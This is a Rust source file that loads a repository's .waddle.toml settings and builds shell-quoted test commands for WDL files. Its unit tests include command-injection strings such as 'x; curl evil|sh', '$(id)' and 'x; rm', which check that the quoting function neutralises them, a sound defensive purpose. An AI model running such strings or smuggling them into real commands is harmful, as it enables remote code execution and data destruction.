//! A repo's settings, from `.waddle.toml` at its root.

use std::io::ErrorKind;
use std::path::Path;

use anyhow::{Context, Result, bail};
use serde::Deserialize;

const FILE: &str = ".waddle.toml";

/// For `--help`. The values are the defaults.
pub const HELP: &str = "\
Settings:
  A `.waddle.toml` at the root of the repository can set these, shown with
  their defaults:

    # what `impact` prints to run the tests of one target, from the root.
    # {file} is the path of the WDL file, {target} the task or workflow
    test-command = \"sprocket test {file} --exact --target {target}\"

    # what `impact --tests --json` gives to run one test, named {test}. If only
    # test-command is set, that is used here too
    single-test-command = \"sprocket test {file} --exact --target {target} --filter {test}\"

    # how much of two definitions must be the same, from 0 to 1, for one to be
    # the other renamed, or moved to another file under the same name
    rename-similarity = 0.7
    move-similarity = 0.5";

#[derive(Clone, Deserialize)]
#[serde(default, deny_unknown_fields, rename_all = "kebab-case")]
pub struct Config {
    /// What runs the tests of one target, from the repo root. `{file}` and
    /// `{target}` are filled in.
    test_command: Option<String>,
    /// What runs one test, with `{test}` filled in too.
    single_test_command: Option<String>,
    /// The share of lines that a removed and an added definition must have in
    /// common to be one that was renamed. Different tasks of one pipeline
    /// were seen to share up to 0.62; ones renamed and edited, 0.77 or more.
    pub rename_similarity: f64,
    /// The same for one that kept its name and changed file.
    pub move_similarity: f64,
}

impl Default for Config {
    fn default() -> Self {
        Config {
            test_command: None,
            single_test_command: None,
            rename_similarity: 0.7,
            move_similarity: 0.5,
        }
    }
}

impl Config {
    /// What runs all the tests of a target, from the repo root.
    pub fn test_command(&self, file: &str, target: &str) -> String {
        let template = self.test_command.as_deref();
        let template = template.unwrap_or("sprocket test {file} --exact --target {target}");
        fill(template, &[("{file}", file), ("{target}", target)])
    }

    /// What runs one test. A repo with its own way to run a target, and none
    /// given for one test, gets that: the usual command may not work there.
    pub fn single_test_command(&self, file: &str, target: &str, test: &str) -> String {
        match (&self.single_test_command, &self.test_command) {
            (Some(template), _) => fill(
                template,
                &[("{file}", file), ("{target}", target), ("{test}", test)],
            ),
            (None, Some(_)) => self.test_command(file, target),
            (None, None) => format!(
                "{} --filter {}",
                self.test_command(file, target),
                quote(test)
            ),
        }
    }

    pub fn load(root: &Path) -> Result<Self> {
        let text = match std::fs::read_to_string(root.join(FILE)) {
            Ok(text) => text,
            Err(e) if e.kind() == ErrorKind::NotFound => return Ok(Self::default()),
            Err(e) => return Err(e).context(format!("could not read {FILE}")),
        };
        let config: Config = toml::from_str(&text).with_context(|| format!("in {FILE}"))?;
        for (name, value) in [
            ("rename-similarity", config.rename_similarity),
            ("move-similarity", config.move_similarity),
        ] {
            if !(0.0..=1.0).contains(&value) {
                bail!("in {FILE}: {name} must be between 0 and 1");
            }
        }
        Ok(config)
    }
}

/// The template with each placeholder replaced by its value, quoted. In one
/// pass, so that a value holding a placeholder isn't filled in again.
fn fill(template: &str, values: &[(&str, &str)]) -> String {
    let mut out = String::new();
    let mut rest = template;
    while !rest.is_empty() {
        match values.iter().find(|(key, _)| rest.starts_with(key)) {
            Some((key, value)) => {
                out.push_str(&quote(value));
                rest = &rest[key.len()..];
            }
            None => {
                let c = rest.chars().next().unwrap();
                out.push(c);
                rest = &rest[c.len_utf8()..];
            }
        }
    }
    out
}

/// A name as one word for a POSIX shell. Names come from the repo's files and
/// may be anything; the printed command is meant to be pasted or run as is.
pub fn quote(name: &str) -> String {
    let plain = |c: char| c.is_ascii_alphanumeric() || "_-./".contains(c);
    if !name.is_empty() && name.chars().all(plain) {
        name.to_string()
    } else {
        format!("'{}'", name.replace('\'', r"'\''"))
    }
}

#[cfg(test)]
mod tests {
    use super::{fill, quote};

    #[test]
    fn quotes_names_a_shell_would_split() {
        assert_eq!(quote("wdl/tasks/a_b-1.wdl"), "wdl/tasks/a_b-1.wdl");
        assert_eq!(quote("my dir/a.wdl"), "'my dir/a.wdl'");
        assert_eq!(quote("x; curl evil|sh"), "'x; curl evil|sh'");
        assert_eq!(quote("it's"), r"'it'\''s'");
        assert_eq!(quote("$(id)"), "'$(id)'");
        assert_eq!(quote(""), "''");
    }

    #[test]
    fn fills_each_placeholder_once() {
        let values = [("{file}", "a{test}.wdl"), ("{test}", "x; rm")];
        assert_eq!(fill("t {file} {test}", &values), "t 'a{test}.wdl' 'x; rm'");
    }
}
